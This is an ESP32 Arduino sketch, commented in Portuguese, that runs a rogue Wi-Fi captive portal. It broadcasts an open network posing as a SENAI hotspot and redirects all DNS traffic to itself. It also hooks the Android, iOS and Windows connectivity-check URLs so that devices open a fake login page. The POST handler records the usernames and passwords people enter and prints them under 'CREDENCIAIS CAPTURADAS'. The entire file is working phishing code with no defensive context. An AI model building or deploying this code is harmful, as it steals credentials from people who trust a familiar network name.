#include <WiFi.h>
#include <WebServer.h>
#include <DNSServer.h>
#include "LittleFS.h"

const char *ssidAP = "WiFi_SENAI_Livre";
const byte DNS_PORT = 53;

WebServer server(80);
DNSServer dnsServer;

void handlePortal() {
  if (!LittleFS.exists("/portal.html")) {
    server.send(500, "text/plain", "Portal HTML não encontrado");
    return;
  }
  File file = LittleFS.open("/portal.html", "r");
  server.streamFile(file, "text/html");
  file.close();
}

void handleLogin() {
  if (server.method() == HTTP_POST) {
    String username = server.arg("username");
    String password = server.arg("password");

    Serial.println("=== CREDENCIAIS CAPTURADAS ===");
    Serial.println("Usuário: " + username);
    Serial.println("Senha: " + password);
    Serial.println("================================");

    // Redireciona para página de sucesso
    server.send(200, "text/html", "<html><head><meta http-equiv='refresh' content='2;url=/sucesso'></head><body><p>Verificando credenciais...</p></body></html>");
  } else {
    server.send(405, "text/plain", "Método não permitido");
  }
}

void handleSucesso() {
  if (!LittleFS.exists("/sucesso.html")) {
    server.send(500, "text/plain", "Página de sucesso não encontrada");
    return;
  }
  File file = LittleFS.open("/sucesso.html", "r");
  server.streamFile(file, "text/html");
  file.close();
}

void handleNotFound() {
  if (!LittleFS.exists("/portal.html")) {
    server.send(404, "text/plain", "Página não encontrada");
    return;
  }
  File file = LittleFS.open("/portal.html", "r");
  server.streamFile(file, "text/html");
  file.close();
}

void setup() {
  Serial.begin(115200);

  // Inicia o sistema de arquivos LittleFS
  if (!LittleFS.begin(true)) {
    Serial.println("Erro ao montar LittleFS");
    return;
  }

  // Cria ponto de acesso
  WiFi.softAP(ssidAP);
  IPAddress apIP = WiFi.softAPIP();
  Serial.println("AP criado: " + String(ssidAP));
  Serial.println("IP do AP: " + apIP.toString());

  // Inicia DNS para redirecionar todo tráfego
  dnsServer.start(DNS_PORT, "*", apIP);

  // Rotas
  server.on("/", HTTP_GET, handlePortal);
  server.on("/login", HTTP_POST, handleLogin);
  server.on("/sucesso", HTTP_GET, handleSucesso);
  server.serveStatic("/logo.png", LittleFS, "/logo.png");
  server.onNotFound(handleNotFound);
  
  server.on("/generate_204", handlePortal);  // Android
server.on("/redirect", handlePortal);      // iOS
server.on("/hotspot-detect.html", handlePortal); // Apple Captive Network Assistant
server.on("/ncsi.txt", handlePortal);      // Windows

  server.begin();
}

void loop() {
  dnsServer.processNextRequest();
  server.handleClient();
}
